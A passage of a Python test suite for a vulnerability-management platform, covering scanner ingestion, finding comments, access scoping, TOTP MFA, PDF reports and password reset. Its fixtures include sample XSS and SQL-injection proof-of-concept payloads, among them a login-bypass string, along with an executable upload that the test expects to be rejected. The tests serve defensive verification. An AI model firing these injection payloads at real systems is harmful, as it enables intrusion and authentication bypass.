    client, db_session, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
):
    import json
    import subprocess
    from app.core.config import get_settings
    from app.tasks import ingestion_tasks

    _, secops_headers = create_test_user(
        db_session, "secops-strix-on@avmrps.local", UserRole.SECOPS
    )
    offline_client = _build_offline_threat_client()
    strix_dir = tmp_path / "strix_runs"
    strix_dir.mkdir(parents=True, exist_ok=True)
    monkeypatch.setenv("STRIX_ENABLED", "true")
    monkeypatch.setenv("STRIX_LLM", "openai/gpt-5.4")
    monkeypatch.setenv("LLM_API_KEY", secrets.token_urlsafe(16))
    monkeypatch.setenv("STRIX_RUNS_DIR", str(strix_dir))
    get_settings.cache_clear()

    recorded_strix: list[tuple[list[str], bool, str | None, dict | None]] = []
    strix_report = {
        "target": "http://127.0.0.1:8080",
        "findings": [
            {
                "title": "Reflected XSS in Search Query",
                "severity": "high",
                "cvss_score": 7.5,
                "cwe_id": "CWE-79",
                "endpoint": "http://127.0.0.1:8080/search?q=test",
                "http_method": "GET",
                "parameter": "q",
                "poc": "GET /search?q=<svg/onload=alert(1)> reflected unescaped",
                "remediation": "Encode output contextually.",
                "validated": True,
            }
        ],
    }

    def fake_strix_run(cmd, shell=True, cwd=None, env=None, **_kwargs):
        recorded_strix.append((list(cmd), shell, cwd, env))
        assert cwd is not None
        (Path(cwd) / "report.json").write_text(json.dumps(strix_report), encoding="utf-8")
        return subprocess.CompletedProcess(args=cmd, returncode=0, stdout="ok", stderr="")

    monkeypatch.setattr(subprocess, "run", fake_strix_run)
    monkeypatch.setattr(
        scans_api,
        "dispatch_active_scan",
        lambda job_id, scanner_type, target, target_hostname=None, scan_mode="SAFE": ingestion_tasks.execute_active_scan(
            db_session,
            UUID(job_id),
            scanner_type,
            target,
            target_hostname=target_hostname,
            threat_client=offline_client,
        ),
    )

    resp = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={
            "scanner_type": "STRIX",
            "target": "http://127.0.0.1:8080",
            "scan_mode": "ACTIVE",
            "authorized": True,
        },
    )
    assert resp.status_code == 202
    job_id = resp.json()["id"]
    job = client.get(f"/api/v1/scans/{job_id}", headers=secops_headers).json()
    assert job["status"] == ScanJobStatus.COMPLETED.value
    assert job["total_findings"] == 1

    assert len(recorded_strix) == 1
    cmd, shell_flag, _cwd, run_env = recorded_strix[0]
    assert shell_flag is False
    assert cmd == ["strix", "-n", "--target", "http://127.0.0.1:8080"]
    assert run_env is not None and run_env["STRIX_LLM"] == "openai/gpt-5.4"

    findings = client.get(f"/api/v1/findings?scan_job_id={job_id}", headers=secops_headers).json()["items"]
    assert len(findings) == 1
    assert findings[0]["confidence"] == "CONFIRMED"
    assert findings[0]["cwe_id"] == "CWE-79"
    assert findings[0]["parameter"] == "q"
    assert "svg/onload" in findings[0]["evidence"]
    get_settings.cache_clear()


def test_strix_placeholder_rejection_and_exit_code_2_ingestion(
    client, db_session, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
):
    import json
    import subprocess
    from app.core.config import get_settings
    from app.tasks import ingestion_tasks

    _, secops_headers = create_test_user(
        db_session, "secops-strix-exit2@avmrps.local", UserRole.SECOPS
    )
    offline_client = _build_offline_threat_client()
    strix_dir = tmp_path / "strix_runs"
    strix_dir.mkdir(parents=True, exist_ok=True)

    # Placeholder values in .env must still report unconfigured
    monkeypatch.setenv("STRIX_ENABLED", "true")
    monkeypatch.setenv("STRIX_LLM", "REPLACE_WITH_MODEL")
    monkeypatch.setenv("LLM_API_KEY", "REPLACE_WITH_YOUR_LLM_API_KEY")
    monkeypatch.setenv("STRIX_RUNS_DIR", str(strix_dir))
    get_settings.cache_clear()

    caps = client.get("/api/v1/scans/capabilities", headers=secops_headers).json()
    assert caps["strix_enabled"] is True
    assert caps["strix_llm_configured"] is False

    # Configured LLM + Strix returning exit code 2 (findings found) with vulnerabilities.json must ingest cleanly
    monkeypatch.setenv("STRIX_LLM", "openai/gpt-4o")
    monkeypatch.setenv("LLM_API_KEY", secrets.token_urlsafe(16))
    get_settings.cache_clear()

    caps2 = client.get("/api/v1/scans/capabilities", headers=secops_headers).json()
    assert caps2["strix_llm_configured"] is True

    vuln_list = [
        {
            "id": "vuln-0001",
            "title": "SQL Injection on /search",
            "severity": "critical",
            "target": "http://lab-sqli-web:5000",
            "endpoint": "http://lab-sqli-web:5000/search?q=alice",
            "method": "GET",
            "cwe": "CWE-89",
            "cvss": 9.8,
            "poc_description": "Error-based SQLi verified",
        }
    ]

    def fake_strix_exit2(cmd, shell=True, cwd=None, **_kwargs):
        (Path(cwd) / "vulnerabilities.json").write_text(
            json.dumps(vuln_list), encoding="utf-8"
        )
        return subprocess.CompletedProcess(args=cmd, returncode=2, stdout="", stderr="")

    monkeypatch.setattr(subprocess, "run", fake_strix_exit2)
    monkeypatch.setattr(
        scans_api,
        "dispatch_active_scan",
        lambda job_id, scanner_type, target, target_hostname=None, scan_mode="SAFE": ingestion_tasks.execute_active_scan(
            db_session,
            UUID(job_id),
            scanner_type,
            target,
            target_hostname=target_hostname,
            threat_client=offline_client,
        ),
    )

    resp = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={
            "scanner_type": "STRIX",
            "target": "http://lab-sqli-web:5000",
            "scan_mode": "ACTIVE",
            "authorized": True,
        },
    )
    assert resp.status_code == 202
    job_id = resp.json()["id"]
    job = client.get(f"/api/v1/scans/{job_id}", headers=secops_headers).json()
    assert job["status"] == ScanJobStatus.COMPLETED.value
    assert job["total_findings"] == 1
    get_settings.cache_clear()


def test_nuclei_clean_zero_byte_and_missing_output_completes_with_zero_findings(
    client, db_session, test_upload_dir: Path, monkeypatch: pytest.MonkeyPatch
):
    import subprocess
    from app.tasks import ingestion_tasks

    _, secops_headers = create_test_user(
        db_session, "secops-nuclei-empty@avmrps.local", UserRole.SECOPS
    )
    offline_client = _build_offline_threat_client()
    monkeypatch.setattr(
        scans_api,
        "dispatch_active_scan",
        lambda job_id, scanner_type, target, target_hostname=None, scan_mode="SAFE": ingestion_tasks.execute_active_scan(
            db_session,
            UUID(job_id),
            scanner_type,
            target,
            target_hostname=target_hostname,
            threat_client=offline_client,
        ),
    )

    # Case 1: Nuclei exits 0 and creates a 0-byte -jsonl output file
    def fake_nuclei_zero_byte(cmd, **_kwargs):
        out_idx = cmd.index("-o") + 1
        Path(cmd[out_idx]).write_bytes(b"")
        return subprocess.CompletedProcess(
            args=cmd, returncode=0, stdout="", stderr="Scan completed in 57.5s"
        )

    monkeypatch.setattr(subprocess, "run", fake_nuclei_zero_byte)
    resp1 = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={
            "scanner_type": "NUCLEI",
            "target": "http://lab-sqli-web:5000",
            "scan_mode": "SAFE",
            "authorized": False,
        },
    )
    assert resp1.status_code == 202
    job1 = client.get(f"/api/v1/scans/{resp1.json()['id']}", headers=secops_headers).json()
    assert job1["status"] == ScanJobStatus.COMPLETED.value
    assert job1["total_findings"] == 0
    assert job1["error_message"] is None

    # Case 2: Nuclei exits 0 without creating the -jsonl file at all
    def fake_nuclei_no_file(cmd, **_kwargs):
        return subprocess.CompletedProcess(
            args=cmd, returncode=0, stdout="", stderr="No templates matched"
        )

    monkeypatch.setattr(subprocess, "run", fake_nuclei_no_file)
    resp2 = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={
            "scanner_type": "NUCLEI",
            "target": "http://lab-sqli-web:5000",
            "scan_mode": "SAFE",
            "authorized": False,
        },
    )
    assert resp2.status_code == 202
    job2 = client.get(f"/api/v1/scans/{resp2.json()['id']}", headers=secops_headers).json()
    assert job2["status"] == ScanJobStatus.COMPLETED.value
    assert job2["total_findings"] == 0
    assert job2["error_message"] is None


def test_finding_comments_mentions_attachments_audit_and_notifications(
    client, db_session, disable_celery_email_dispatch, monkeypatch: pytest.MonkeyPatch
):
    admin_user, admin_headers = create_test_user(
        db_session, "admin-collab@avmrps.local", UserRole.ADMIN, "Alice Admin"
    )
    secops_user, secops_headers = create_test_user(
        db_session, "secops-collab@avmrps.local", UserRole.SECOPS, "Sam SecOps"
    )
    devops_user, devops_headers = create_test_user(
        db_session, "devops-collab@avmrps.local", UserRole.DEVOPS_LEAD, "Dana DevOps"
    )

    offline_client = _build_offline_threat_client()
    monkeypatch.setattr(
        scans_api,
        "dispatch_scan_ingestion",
        lambda job_id: process_scan_job(db_session, UUID(job_id), offline_client),
    )

    trivy_bytes = (FIXTURES_DIR / "trivy_initial.json").read_bytes()
    client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.TRIVY.value, "target_hostname": "collab-web"},
        files={"file": ("trivy_initial.json", trivy_bytes, "application/json")},
    )
    findings = client.get("/api/v1/findings?search=collab-web", headers=secops_headers).json()["items"]
    assert len(findings) >= 1
    finding_id = findings[0]["id"]

    # Assign ticket to Dana DevOps so owner notification is also tested
    patch_resp = client.patch(
        f"/api/v1/findings/{finding_id}",
        headers=secops_headers,
        json={"assigned_user_id": str(devops_user.id)},
    )
    assert patch_resp.status_code == 200
    disable_celery_email_dispatch.clear()

    # Check mentionable users list
    mention_resp = client.get("/api/v1/users/mentionable", headers=secops_headers)
    assert mention_resp.status_code == 200
    mention_emails = {u["email"] for u in mention_resp.json()}
    assert {"admin-collab@avmrps.local", "secops-collab@avmrps.local", "devops-collab@avmrps.local"} <= mention_emails
    sam_entry = next(u for u in mention_resp.json() if u["email"] == "secops-collab@avmrps.local")
    assert sam_entry["initials"] == "SS"

    # Empty message rejected
    empty_resp = client.post(
        f"/api/v1/findings/{finding_id}/comments",
        headers=secops_headers,
        data={"body": "   "},
    )
    assert empty_resp.status_code == 422

    # Disallowed executable extension rejected
    bad_ext = client.post(
        f"/api/v1/findings/{finding_id}/comments",
        headers=secops_headers,
        data={"body": "Attempted unsafe upload"},
        files=[("files", ("payload.sh", b"#!/bin/sh\necho hi", "text/x-shellscript"))],
    )
    assert bad_ext.status_code == 400

    # Valid comment with @mention of Alice Admin + text attachment by Sam SecOps
    import json

    evidence_bytes = b"PoC verification log: SQLi reproduced on /search?q=test\n"
    post_resp = client.post(
        f"/api/v1/findings/{finding_id}/comments",
        headers=secops_headers,
        data={
            "body": "**Confirmed** with @Alice Admin — please review attached log.",
            "mentioned_user_ids": json.dumps([str(admin_user.id)]),
        },
        files=[("files", ("triage-notes.txt", evidence_bytes, "text/plain"))],
    )
    assert post_resp.status_code == 201
    created = post_resp.json()
    assert created["author_name"] == "Sam SecOps"
    assert created["author_initials"] == "SS"
    assert len(created["mentioned_users"]) == 1
    assert created["mentioned_users"][0]["id"] == str(admin_user.id)
    assert len(created["attachments"]) == 1
    att = created["attachments"][0]
    assert att["filename"] == "triage-notes.txt"
    assert att["size_bytes"] == len(evidence_bytes)

    # Verify thread persistence & detail comment_count + FINDING_COMMENT_ADDED audit log
    list_resp = client.get(f"/api/v1/findings/{finding_id}/comments", headers=devops_headers)
    assert list_resp.status_code == 200
    assert len(list_resp.json()) == 1

    detail_resp = client.get(f"/api/v1/findings/{finding_id}", headers=admin_headers).json()
    assert detail_resp["comment_count"] == 1
    assert any(log["action"] == "FINDING_COMMENT_ADDED" for log in detail_resp["audit_logs"])

    # Verify authenticated attachment download
    dl_resp = client.get(att["download_url"], headers=admin_headers)
    assert dl_resp.status_code == 200
    assert dl_resp.content == evidence_bytes
    assert dl_resp.headers.get("x-content-type-options") == "nosniff"
    assert "triage-notes.txt" in dl_resp.headers.get("content-disposition", "")

    # Verify both @mentioned user (Alice Admin) and assigned owner (Dana DevOps) received Celery notifications, excluding author (Sam)
    notified_recipients = {item["recipient"] for item in disable_celery_email_dispatch}
    assert notified_recipients == {"admin-collab@avmrps.local", "devops-collab@avmrps.local"}


def test_developer_vulnerability_scoped_authorization(
    client, db_session, disable_celery_email_dispatch, monkeypatch: pytest.MonkeyPatch
):
    admin_user, admin_headers = create_test_user(
        db_session, "admin-scope@avmrps.local", UserRole.ADMIN, "Admin Scope"
    )
    dev_user, dev_headers = create_test_user(
        db_session, "dev1@avmrps.local", UserRole.DEVELOPER, "Dev1"
    )

    offline_client = _build_offline_threat_client()
    monkeypatch.setattr(
        scans_api,
        "dispatch_scan_ingestion",
        lambda job_id: process_scan_job(db_session, UUID(job_id), offline_client),
    )

    trivy_bytes = (FIXTURES_DIR / "trivy_initial.json").read_bytes()
    client.post(
        "/api/v1/scans/upload",
        headers=admin_headers,
        data={"scanner_type": ScannerType.TRIVY.value, "target_hostname": "scope-app"},
        files={"file": ("trivy_initial.json", trivy_bytes, "application/json")},
    )
    all_findings = client.get("/api/v1/findings", headers=admin_headers).json()["items"]
    assert len(all_findings) >= 2
    granted_finding = all_findings[0]
    denied_finding = all_findings[1]

    # Before any grant, Developer sees 0 findings and gets 403 on direct ID access
    assert client.get("/api/v1/findings", headers=dev_headers).json()["total"] == 0
    assert (
        client.get(f"/api/v1/findings/{granted_finding['id']}", headers=dev_headers).status_code
        == 403
    )

    # Admin grants exactly 1 finding to Dev1 via PUT /api/v1/users/{id}/access
    grant_resp = client.put(
        f"/api/v1/users/{dev_user.id}/access",
        headers=admin_headers,
        json={"finding_ids": [granted_finding["id"]]},
    )
    assert grant_resp.status_code == 200
    assert grant_resp.json()["effective_finding_ids"] == [granted_finding["id"]]

    # Developer sees ONLY the 1 granted finding in /findings, /analytics/summary, and /reports/preview
    dev_list = client.get("/api/v1/findings", headers=dev_headers).json()
    assert dev_list["total"] == 1
    assert dev_list["items"][0]["id"] == granted_finding["id"]

    dev_summary = client.get("/api/v1/analytics/summary", headers=dev_headers).json()
    assert dev_summary["total_findings"] == 1

    dev_report = client.get("/api/v1/reports/preview", headers=dev_headers).json()
    assert dev_report["total_findings"] == 1

    # Developer can read/comment/update status on granted finding
    assert (
        client.get(f"/api/v1/findings/{granted_finding['id']}", headers=dev_headers).status_code
        == 200
    )
    assert (
        client.patch(
            f"/api/v1/findings/{granted_finding['id']}",
            headers=dev_headers,
            json={"status": "IN_PROGRESS"},
        ).status_code
        == 200
    )
    assert (
        client.post(
            f"/api/v1/findings/{granted_finding['id']}/comments",
            headers=dev_headers,
            data={"body": "Working on fix"},
        ).status_code
        == 201
    )

    # Developer gets 403 Forbidden on denied finding across detail, patch, and comments
    assert (
        client.get(f"/api/v1/findings/{denied_finding['id']}", headers=dev_headers).status_code
        == 403
    )
    assert (
        client.patch(
            f"/api/v1/findings/{denied_finding['id']}",
            headers=dev_headers,
            json={"status": "IN_PROGRESS"},
        ).status_code
        == 403
    )
    assert (
        client.get(
            f"/api/v1/findings/{denied_finding['id']}/comments", headers=dev_headers
        ).status_code
        == 403
    )
    assert (
        client.post(
            f"/api/v1/findings/{denied_finding['id']}/comments",
            headers=dev_headers,
            data={"body": "Unauthorized attempt"},
        ).status_code
        == 403
    )

    # Developer cannot manage access or list admin access endpoints
    assert client.get(f"/api/v1/users/{dev_user.id}/access", headers=dev_headers).status_code == 403


def test_totp_mfa_setup_login_recovery_disable_and_admin_reset(client, db_session):
    import pyotp
    from sqlalchemy import select

    admin_user, admin_headers = create_test_user(
        db_session, "admin-mfa@avmrps.local", UserRole.ADMIN, "Admin MFA"
    )
    user_pwd = "StrongMfaPass2026!"
    create_resp = client.post(
        "/api/v1/auth/users",
        headers=admin_headers,
        json={
            "email": "mfa-user@avmrps.local",
            "password": user_pwd,
            "full_name": "MFA Tester",
            "role": "Developer",
        },
    )
    assert create_resp.status_code == 201
    target_user_id = create_resp.json()["id"]

    # Initial login succeeds without MFA
    login1 = client.post(
        "/api/v1/auth/login",
        json={"email": "mfa-user@avmrps.local", "password": user_pwd},
    )
    assert login1.status_code == 200
    assert login1.json()["mfa_required"] is False
    user_headers = {"Authorization": f"Bearer {login1.json()['access_token']}"}

    # Step 1: Setup MFA -> receives secret, otpauth URI, and PNG QR data URL
    setup_resp = client.post("/api/v1/auth/mfa/setup", headers=user_headers)
    assert setup_resp.status_code == 200
    setup_data = setup_resp.json()
    secret = setup_data["secret"]
    assert setup_data["otpauth_uri"].startswith("otpauth://totp/AVMRPS:")
    assert "issuer=AVMRPS" in setup_data["otpauth_uri"]
    assert setup_data["qr_code_data_url"].startswith("data:image/png;base64,")

    # Wrong code fails verification
    bad_verify = client.post(
        "/api/v1/auth/mfa/verify-setup",
        headers=user_headers,
        json={"code": "000000"},
    )
    assert bad_verify.status_code == 400

    # Valid TOTP code enables MFA and returns 8 one-time recovery codes
    live_code = pyotp.TOTP(secret).now()
    verify_resp = client.post(
        "/api/v1/auth/mfa/verify-setup",
        headers=user_headers,
        json={"code": live_code},
    )
    assert verify_resp.status_code == 200
    verify_data = verify_resp.json()
    assert verify_data["mfa_enabled"] is True
    assert len(verify_data["recovery_codes"]) == 8
    recovery_code = verify_data["recovery_codes"][0]

    # Next login requires MFA and returns short-lived mfa_token (NOT usable as session bearer)
    login2 = client.post(
        "/api/v1/auth/login",
        json={"email": "mfa-user@avmrps.local", "password": user_pwd},
    )
    assert login2.status_code == 200
    assert login2.json()["mfa_required"] is True
    mfa_token = login2.json()["mfa_token"]
    assert mfa_token
    assert login2.json()["access_token"] is None

    # Challenge token must be rejected on protected API endpoints
    assert (
        client.get("/api/v1/auth/me", headers={"Authorization": f"Bearer {mfa_token}"}).status_code
        == 401
    )

    # Wrong TOTP code fails and logs MFA_LOGIN_FAILED
    bad_mfa_login = client.post(
        "/api/v1/auth/login/mfa",
        json={"mfa_token": mfa_token, "code": "999999"},
    )
    assert bad_mfa_login.status_code == 401

    # Valid TOTP code completes login
    ok_mfa_login = client.post(
        "/api/v1/auth/login/mfa",
        json={"mfa_token": mfa_token, "code": pyotp.TOTP(secret).now()},
    )
    assert ok_mfa_login.status_code == 200
    assert ok_mfa_login.json()["mfa_required"] is False
    assert ok_mfa_login.json()["access_token"]
    assert ok_mfa_login.json()["user"]["mfa_enabled"] is True

    # One-time recovery code works once and cannot be reused
    login3 = client.post(
        "/api/v1/auth/login",
        json={"email": "mfa-user@avmrps.local", "password": user_pwd},
    ).json()
    rec_ok = client.post(
        "/api/v1/auth/login/mfa",
        json={"mfa_token": login3["mfa_token"], "code": recovery_code},
    )
    assert rec_ok.status_code == 200

    rec_reuse = client.post(
        "/api/v1/auth/login/mfa",
        json={"mfa_token": login3["mfa_token"], "code": recovery_code},
    )
    assert rec_reuse.status_code == 401

    # Admin reset-mfa clears MFA and logs USER_MFA_RESET
    reset_resp = client.post(
        f"/api/v1/users/{target_user_id}/reset-mfa",
        headers=admin_headers,
    )
    assert reset_resp.status_code == 200
    assert reset_resp.json()["mfa_enabled"] is False

    # Re-enable and verify user self-disable with password
    setup2 = client.post("/api/v1/auth/mfa/setup", headers=user_headers).json()
    client.post(
        "/api/v1/auth/mfa/verify-setup",
        headers=user_headers,
        json={"code": pyotp.TOTP(setup2["secret"]).now()},
    )
    disable_resp = client.post(
        "/api/v1/auth/mfa/disable",
        headers=user_headers,
        json={"password": user_pwd},
    )
    assert disable_resp.status_code == 200
    assert disable_resp.json()["mfa_enabled"] is False

    actions = {
        log.action for log in db_session.scalars(select(AuditLog)).all()
    }
    assert {"MFA_ENABLED", "MFA_LOGIN_FAILED", "USER_MFA_RESET", "MFA_DISABLED"} <= actions


def test_admin_mfa_policy_enforcement_forced_setup_and_cross_admin_recovery(client, db_session):
    import pyotp
    from sqlalchemy import select

    admin_a, admin_a_headers = create_test_user(
        db_session, "admin-a@avmrps.local", UserRole.ADMIN, "Admin A"
    )
    admin_b_pwd = "AdminBStrongPass2026!"
    dev_pwd = "DevForcedMfaPass2026!"

    # Admin A creates Admin B and Dev1
    admin_b = client.post(
        "/api/v1/auth/users",
        headers=admin_a_headers,
        json={
            "email": "admin-b@avmrps.local",
            "password": admin_b_pwd,
            "full_name": "Admin B",
            "role": "Admin",
        },
    ).json()
    dev1 = client.post(
        "/api/v1/auth/users",
        headers=admin_a_headers,
        json={
            "email": "dev-forced@avmrps.local",
            "password": dev_pwd,
            "full_name": "Dev Forced",
            "role": "Developer",
        },
    ).json()

    # 1. Admin A enforces MFA on Dev1 -> status becomes mfa_required=True, mfa_enabled=False
    req_resp = client.patch(
        f"/api/v1/users/{dev1['id']}/mfa-policy",
        headers=admin_a_headers,
        json={"mfa_required": True},
    )
    assert req_resp.status_code == 200
    assert req_resp.json()["mfa_required"] is True
    assert req_resp.json()["mfa_effectively_required"] is True
    assert req_resp.json()["mfa_enabled"] is False

    # 2. Logging in as Dev1 forces Microsoft Authenticator setup (mfa_setup_required=True)
    dev_login = client.post(
        "/api/v1/auth/login",
        json={"email": "dev-forced@avmrps.local", "password": dev_pwd},
    )
    assert dev_login.status_code == 200
    body = dev_login.json()
    assert body["mfa_setup_required"] is True
    assert body["mfa_required"] is False
    assert body["access_token"] is None
    setup_token = body["mfa_token"]
    assert setup_token
    assert body["mfa_setup"]["qr_code_data_url"].startswith("data:image/png;base64,")
    secret = body["mfa_setup"]["secret"]

    # Setup token cannot access protected routes before enrollment completes
    assert (
        client.get("/api/v1/findings", headers={"Authorization": f"Bearer {setup_token}"}).status_code
        == 401
    )

    # Complete mandatory enrollment with live 6-digit TOTP code -> full JWT + 8 recovery codes
    complete_resp = client.post(
        "/api/v1/auth/login/mfa-setup/verify",
        json={"mfa_token": setup_token, "code": pyotp.TOTP(secret).now()},
    )
    assert complete_resp.status_code == 200
    comp_data = complete_resp.json()
    assert comp_data["access_token"]
    assert comp_data["user"]["mfa_enabled"] is True
    assert len(comp_data["recovery_codes"]) == 8

    # Enforced non-admin cannot self-disable MFA
    dev_headers = {"Authorization": f"Bearer {comp_data['access_token']}"}
    self_disable = client.post(
        "/api/v1/auth/mfa/disable",
        headers=dev_headers,
        json={"password": dev_pwd},
    )
    assert self_disable.status_code == 403

    # 3. Admin B enables MFA, gets locked out, and Admin A disables/resets Admin B's MFA
    ab_login = client.post(
        "/api/v1/auth/login",
        json={"email": "admin-b@avmrps.local", "password": admin_b_pwd},
    ).json()
    ab_headers = {"Authorization": f"Bearer {ab_login['access_token']}"}
    ab_setup = client.post("/api/v1/auth/mfa/setup", headers=ab_headers).json()
    client.post(
        "/api/v1/auth/mfa/verify-setup",
        headers=ab_headers,
        json={"code": pyotp.TOTP(ab_setup["secret"]).now()},
    )
    # Also mark Admin B as mfa_required=True first
    client.patch(
        f"/api/v1/users/{admin_b['id']}/mfa-policy",
        headers=admin_a_headers,
        json={"mfa_required": True},
    )
    # Confirm Admin B currently requires MFA at login
    ab_locked = client.post(
        "/api/v1/auth/login",
        json={"email": "admin-b@avmrps.local", "password": admin_b_pwd},
    ).json()
    assert ab_locked["mfa_required"] is True

    # Admin A disables MFA on Admin B (clears secret + recovery codes + waives requirement)
    dis_resp = client.post(
        f"/api/v1/users/{admin_b['id']}/disable-mfa",
        headers=admin_a_headers,
    )
    assert dis_resp.status_code == 200
    assert dis_resp.json()["mfa_enabled"] is False
    assert dis_resp.json()["mfa_required"] is False

    # Admin B can now log in immediately without MFA prompt
    ab_recovered = client.post(
        "/api/v1/auth/login",
        json={"email": "admin-b@avmrps.local", "password": admin_b_pwd},
    ).json()
    assert ab_recovered["mfa_required"] is False
    assert ab_recovered["mfa_setup_required"] is False
    assert ab_recovered["access_token"]

    # 4. Global policy toggle: enforce_mfa_for_admins forces Admin B into setup on next login
    gp_resp = client.patch(
        "/api/v1/users/mfa-policy",
        headers=admin_a_headers,
        json={"enforce_mfa_for_admins": True, "enforce_mfa_for_all": False},
    )
    assert gp_resp.status_code == 200
    assert gp_resp.json()["enforce_mfa_for_admins"] is True

    ab_forced = client.post(
        "/api/v1/auth/login",
        json={"email": "admin-b@avmrps.local", "password": admin_b_pwd},
    ).json()
    assert ab_forced["mfa_setup_required"] is True

    # Verify audit trail recorded every required action
    actions = {log.action for log in db_session.scalars(select(AuditLog)).all()}
    assert {
        "MFA_POLICY_UPDATED",
        "MFA_ENFORCED_GLOBAL",
        "USER_MFA_DISABLED",
        "MFA_ENABLED",
    } <= actions


def test_six_section_pdf_deduped_endpoints_and_tailored_remediations(
    client, db_session, monkeypatch: pytest.MonkeyPatch
):
    import json
    from app.services.report_generator import (
        build_report_data,
        build_tailored_remediation_steps,
        format_asset_display,
        generate_pdf_report,
    )

    assert format_asset_display("/search", "/search", "http://lab-sqli-web:5000") == "lab-sqli-web /search"
    assert format_asset_display("/login", "/login", "http://lab-sqli-web:5000") == "lab-sqli-web /login"
    assert format_asset_display("lab-sqli-web", "http://lab-sqli-web:5000/greet", "http://lab-sqli-web:5000") == "lab-sqli-web /greet"

    _, admin_headers = create_test_user(
        db_session, "pdf-admin@avmrps.local", UserRole.ADMIN, "PDF Admin"
    )
    offline_client = _build_offline_threat_client()
    monkeypatch.setattr(
        scans_api,
        "dispatch_scan_ingestion",
        lambda job_id: process_scan_job(db_session, UUID(job_id), offline_client),
    )

    strix_payload = [
        {
            "id": "vuln-0001",
            "title": "SQL Injection in /search q parameter",
            "severity": "high",
            "target": "/search",
            "endpoint": "/search",
            "method": "GET",
            "cvss": 8.6,
            "description": "The `q` parameter in `/search` concatenates SQL input.\n\nImpact: Extract database rows.\n\nRemediation: Use parameterized LIKE queries.",
            "poc_description": "GET /search?q=' OR '1'='1",
        },
        {
            "id": "vuln-0002",
            "title": "SQL Injection in /login username parameter",
            "severity": "high",
            "target": "/login",
            "endpoint": "/login",
            "method": "POST",
            "cvss": 8.8,
            "description": "The `username` parameter in `/login` concatenates SQL input.\n\nImpact: Authentication bypass.\n\nRemediation: Bind username parameter.",
            "poc_description": "POST /login username=admin' OR '1'='1",
        },
        {
            "id": "vuln-0003",
            "title": "Reflected XSS in /greet name parameter",
            "severity": "medium",
            "target": "/greet",
            "endpoint": "/greet",
            "method": "GET",
            "cvss": 6.1,
            "description": "The `name` parameter in `/greet` reflects unescaped HTML.",
            "poc_description": "GET /greet?name=<script>alert(1)</script>",
        },
        {
            "id": "vuln-0004",
            "title": "Information Disclosure via /debug/env endpoint",
            "severity": "medium",
            "target": "/debug/env",
            "endpoint": "/debug/env",
            "method": "GET",
            "cvss": 5.3,
            "description": "The `/debug/env` endpoint exposes Flask metadata and DB path.",
            "poc_description": "GET /debug/env",
        },
    ]

    up = client.post(
        "/api/v1/scans/upload",
        headers=admin_headers,
        data={"scanner_type": ScannerType.STRIX.value},
        files={"file": ("strix_lab.json", json.dumps(strix_payload).encode("utf-8"), "application/json")},
    )
    assert up.status_code == 202
    job_id = UUID(up.json()["id"])

    # Set scan_job.target to match active scan behavior
    from sqlalchemy import select as sa_select
    from app.db.models import ScanJob

    job = db_session.scalar(sa_select(ScanJob).where(ScanJob.id == job_id))
    assert job is not None
    job.target = "http://lab-sqli-web:5000"
    db_session.commit()

    report = build_report_data(db_session, scan_job_id=job_id, prepared_by="PDF Admin (pdf-admin@avmrps.local)")
    assert report.total_findings == 4
    assert len(report.rows) == 4
    # Confirm no duplicated endpoint labels
    for r in report.rows:
        assert "/search /search" not in r.display_asset
        assert "/login /login" not in r.display_asset
        assert r.display_asset.startswith("lab-sqli-web /")

    # Confirm all 4 findings receive distinct tailored remediation plans
    rem_fingerprints = set()
    for r in report.rows:
        steps, verify = build_tailored_remediation_steps(r)
        assert len(steps) >= 3
        assert verify
        rem_fingerprints.add(steps[0])
    assert len(rem_fingerprints) == 4

    pdf_bytes = generate_pdf_report(report)
    assert pdf_bytes.startswith(b"%PDF-")
    assert len(pdf_bytes) > 4000

    # Also verify API export endpoint returns valid PDF
    api_pdf = client.get(f"/api/v1/reports/export?format=pdf&scan_job_id={job_id}", headers=admin_headers)
    assert api_pdf.status_code == 200
    assert api_pdf.headers["content-type"] == "application/pdf"
    assert api_pdf.content.startswith(b"%PDF-")


def test_password_reset_forgot_complete_reuse_and_admin_trigger(
    client, db_session, disable_celery_email_dispatch
):
    from urllib.parse import parse_qs, urlparse
    from sqlalchemy import select as sa_select
    from app.db.models import PasswordResetToken

    admin_user, admin_headers = create_test_user(
        db_session, "admin-pw@avmrps.local", UserRole.ADMIN, "Admin PW"
    )
    target_user = client.post(
        "/api/v1/auth/users",
        headers=admin_headers,
        json={
            "email": "reset-target@avmrps.local",
            "password": "OldPassword2026!",
            "full_name": "Reset Target",
            "role": "Developer",
        },
    ).json()
    disable_celery_email_dispatch.clear()

    # 1. Unknown email still returns generic 200 OK and dispatches 0 emails
    unknown_resp = client.post(
        "/api/v1/auth/forgot-password",
        json={"email": "nobody@avmrps.local"},
    )
    assert unknown_resp.status_code == 200
    assert "if an account exists" in unknown_resp.json()["message"].lower()
    assert len(disable_celery_email_dispatch) == 0

    # 2. Existing user triggers forgot-password -> stores SHA-256 hash only & dispatches link
    forgot_resp = client.post(
        "/api/v1/auth/forgot-password",
        json={"email": "reset-target@avmrps.local"},
    )
    assert forgot_resp.status_code == 200
    assert len(disable_celery_email_dispatch) == 1
    dispatched = disable_celery_email_dispatch[0]
    assert dispatched["recipient"] == "reset-target@avmrps.local"
    reset_url = dispatched["reset_url"]
    assert "/reset-password?token=" in reset_url
    raw_token = parse_qs(urlparse(reset_url).query)["token"][0]

    # Raw token must NOT appear in DB; only SHA-256 hash is stored
    stored_tokens = db_session.scalars(sa_select(PasswordResetToken)).all()
    assert len(stored_tokens) == 1
    assert stored_tokens[0].token_hash != raw_token
    assert len(stored_tokens[0].token_hash) == 64

    # 3. Complete reset -> login works with new password, fails with old password
    reset_ok = client.post(
        "/api/v1/auth/reset-password",
        json={"token": raw_token, "new_password": "NewSecurePassword2026!"},
    )
    assert reset_ok.status_code == 200

    assert (
        client.post(
            "/api/v1/auth/login",
            json={"email": "reset-target@avmrps.local", "password": "OldPassword2026!"},
        ).status_code
        == 401
    )
    assert (
        client.post(
            "/api/v1/auth/login",
            json={"email": "reset-target@avmrps.local", "password": "NewSecurePassword2026!"},
        ).status_code
        == 200
    )

    # 4. Reusing the same token must fail with 400
    reuse_resp = client.post(
